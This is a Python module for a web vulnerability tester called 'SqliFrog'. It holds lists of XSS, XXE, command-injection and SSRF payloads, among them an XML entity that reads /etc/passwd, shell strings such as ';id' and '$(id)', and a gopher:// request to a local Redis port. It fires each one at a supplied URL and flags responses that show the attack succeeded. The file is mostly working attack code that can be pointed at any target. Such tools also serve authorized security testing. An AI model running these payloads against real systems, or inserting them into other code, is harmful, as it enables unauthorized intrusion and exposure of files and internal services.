# SqliFrog — XSS / XXE / SSRF / command injection tester
import urllib.parse

import aiohttp

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "'\"><script>alert(1)</script>",
    "\"><img src=x onerror=alert(1)>",
    "'><svg/onload=alert(1)>",
    "javascript:alert(1)",
]

XXE_PAYLOAD = """<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>"""

CMDI_PAYLOADS = [
    ";id",
    "|id",
    "&&id",
    "$(id)",
    "`id`",
]

SSRF_PAYLOADS = [
    "http://127.0.0.1:80",
    "http://localhost:8080",
    "file:///etc/passwd",
    "gopher://127.0.0.1:6379/_INFO",
]


def _inject_query(url, param, payload):
    parsed = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    qs[param] = [payload]
    new_q = urllib.parse.urlencode(qs, doseq=True)
    return urllib.parse.urlunparse(parsed._replace(query=new_q))


class XssXxeTester:
    def __init__(self, url, param=None, user_agent=None, timeout=15):
        self.url = url
        self.param = param
        self.ua = user_agent or "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
        self.timeout = timeout

    async def _get(self, session, url):
        try:
            async with session.get(url, headers={"User-Agent": self.ua}) as r:
                return r.status, await r.text(errors="ignore")
        except Exception as e:
            return 0, str(e)

    async def _post(self, session, data, headers=None):
        try:
            async with session.post(self.url, data=data, headers={"User-Agent": self.ua, **(headers or {})}) as r:
                return r.status, await r.text(errors="ignore")
        except Exception as e:
            return 0, str(e)

    async def run(self, param: str | None = None) -> list[tuple[str, str, int]]:
        param = param or self.param
        if not param:
            return []

        timeout = aiohttp.ClientTimeout(total=self.timeout)
        findings = []
        async with aiohttp.ClientSession(timeout=timeout) as session:
            for payload in XSS_PAYLOADS:
                url = _inject_query(self.url, param, payload)
                st, body = await self._get(session, url)
                if payload in body or "alert(1)" in body:
                    findings.append(("XSS", payload, st))

            # XXE
            st, body = await self._post(session, XXE_PAYLOAD,
                                        headers={"Content-Type": "application/xml"})
            if "root:" in body or "xxe" in body.lower():
                findings.append(("XXE", "xml entity", st))

            # CMDi
            for p in CMDI_PAYLOADS:
                url = _inject_query(self.url, param, p)
                st, body = await self._get(session, url)
                if "uid=" in body or "gid=" in body:
                    findings.append(("CMDi", p, st))

            # SSRF
            for p in SSRF_PAYLOADS:
                url = _inject_query(self.url, param, p)
                st, body = await self._get(session, url)
                if "root:" in body or "redis" in body.lower():
                    findings.append(("SSRF", p, st))

        return findings